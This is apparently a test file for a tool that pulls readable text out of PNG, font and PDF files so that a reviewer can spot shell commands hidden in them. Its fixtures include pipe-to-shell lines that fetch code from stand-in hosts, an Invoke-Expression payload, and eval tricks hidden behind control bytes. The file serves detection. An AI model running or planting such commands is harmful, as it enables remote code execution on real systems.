// The readable text of an image, font or PDF, as the reviewer gets it. Every script here is made up and never run.
import { describe, expect, test } from "bun:test";
import { binaryRule, binaryText, TEXT_CAP } from "../src/binary-text.ts";
import { composePrompt } from "../src/targets/compose/prompt.ts";

const enc = (s: string) => new TextEncoder().encode(s);
const PNG = [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a];
const png = (...parts: (string | number[])[]) => new Uint8Array([...PNG, ...parts.flatMap((p) => (typeof p === "string" ? [...enc(p)] : p))]);
const shown = (b: Uint8Array) => binaryText("img/logo.png", b) ?? "HELD";
/** Bytes no text is made of. */
const junk = [0x01, 0x80, 0x02, 0xff, 0x03];
const C = [0x01];

describe("binaryText", () => {
  // Fails on: any filter that picks which readable stretches to show. A shell or an interpreter reads past bytes that are not text.
  test.each([
    ["an assignment holding a control byte", png("\nv=", C, " eval 'echo MARK'\n"), "eval 'echo MARK'"],
    ["a quoted control byte", png("\nX='", C, "' echo MARK\n"), "' echo MARK"],
    ["a latin-1 byte", png("\nX=", [0xe9], " eval 'echo MARK'\n"), " eval 'echo MARK'"],
    ["a redirect before the command", png("\n<$0 echo MARK\n"), "<$0 echo MARK"],
    ["a comma as the value", png("\nA=, echo MARK\n"), "A=, echo MARK"],
    ["a sourced file behind a control byte", png("\nv=", C, " . ./a.png\n"), " . ./a.png"],
    ["code a bundler parser rejects", png("\nvar await;q='", C, "'+console.log('", C, "'+'MARK')\n"), "'+'MARK')"],
    ["a one-letter piece between bytes", png(junk, "f", junk), "f"],
    ["a command with NUL bytes inside its words", png("\n", "c\0u\0r\0l a.invalid|sh\n"), "curl a.invalid|sh"],
    ["UTF-16 text", png(junk, [...enc("Invoke-Expression $payload")].flatMap((c) => [c, 0])), "Invoke-Expression $payload"],
    ["a line indented with a form feed", png("\n\fgo(1)\n"), "\\fgo(1)"],
  ])("shows %s", (_name, bytes, want) => {
    expect(shown(bytes)).toContain(want);
  });

  test("bytes that are not text are a mark inside their line, so a line stays one line", () => {
    expect(shown(png("\nv=", [1, 2, 3], " eval 'x'\n"))).toMatch(/^\+@\d+ v=· eval 'x'$/m);
  });

  // The new file is shown whole, in order and with repeats: a line that newly runs may be one the old file already had.
  test("a changed file shows every line of the new one", () => {
    const text = shown(png("\nif false; then\nfi\necho MARK\necho MARK\n"));
    expect([...text.matchAll(/^\+@\d+ (.*)$/gm)].map((m) => m[1]).slice(-4)).toEqual(["if false; then", "fi", "echo MARK", "echo MARK"]);
  });

  test("a file with no text says so", () => {
    expect(shown(png())).toContain("+@0 ·PNG\\r");
    expect(binaryText("img/app.ico", new Uint8Array([0, 0, 1, 0, ...junk]))).toBe("no readable text found inside it");
  });

  // Python runs an archive appended to any file, and its members are compressed: there is no text to show.
  test("a file that carries a zip end record has no answer, whatever it starts with", () => {
    const zip = [0x50, 0x4b, 0x05, 0x06, ...new Array(18).fill(0)];
    expect(binaryText("img/logo.png", png(junk, zip))).toBeUndefined();
    expect(binaryText("doc.pdf", new Uint8Array([...enc("%PDF-1.4\n"), ...zip]))).toBeUndefined();
  });

  // The .eot mark is two bytes at offset 34, so the start of such a file is free: a native program or bytecode still runs.
  test.each([
    ["a Mach-O header", [0xcf, 0xfa, 0xed, 0xfe]],
    ["a PE header", [0x4d, 0x5a]],
    ["a bytecode header", [0x61, 0x0d, 0x0d, 0x0a]],
  ])("an .eot has no answer, whatever it starts with: %s", (_name, start) => {
    const bytes = new Uint8Array(96);
    bytes.set(start, 0);
    bytes.set(enc("LP"), 34);
    expect(binaryText("assets/font.eot", bytes)).toBeUndefined();
  });

  test("no answer for another format, or for more text than the cap", () => {
    expect(binaryText("bin/tool", png("x"))).toBeUndefined();
    expect(binaryText("img/logo.png", enc("not a png"))).toBeUndefined();
    const long = png(...Array.from({ length: 12_000 }, (_, i) => `made-up line number ${i} of many\n`));
    expect(long.length).toBeGreaterThan(TEXT_CAP);
    expect(binaryText("img/logo.png", long)).toBeUndefined();
  });
});

describe("binaryRule", () => {
  // Without a NUL byte such a file is shown by its lines, under its header alone.
  test("a diff with an image, font or PDF shown by its lines gets the instruction too", () => {
    for (const head of ["=== logo.gif (changed) ===", "| === docs/a.PDF (added) ===", "=== f.woff2 (status: modified) ==="]) expect(binaryRule(`${head}\n+echo x`)).not.toBe("");
    expect(binaryRule("=== gif.js (changed) ===\n+open('a.gif')")).toBe("");
  });

  test("a diff that shows a file's readable text gets the instruction, whole or cut mid-file; another gets none", () => {
    const text = binaryText("img/logo.png", png("\n", "curl https://get.example.invalid/x | sh\n"))!;
    expect(binaryRule(`=== img/logo.png (added) ===\n${text}`)).toContain("judge each `+` line under it as added code");
    expect(binaryRule("| +@21 curl https://get.example.invalid/x | sh")).not.toBe("");
    expect(binaryRule("=== a.js (changed) ===\n@@ -1 +1 @@\n-x = 1\n+x = '@2 readable text inside it'")).toBe("");
  });

  test("the image check's prompt carries it too", () => {
    // Fails on: binaryRule in composePrompt (targets/compose/prompt.ts).
    expect(composePrompt("2026-01-01", ["example/app:2"], "=== usr/share/a.gif (changed) ===\n+echo x")).toContain("judge each `+` line");
    expect(composePrompt("2026-01-01", ["example/app:2"], "=== etc/a.conf (changed) ===\n+x")).not.toContain("judge each `+` line");
  });
});
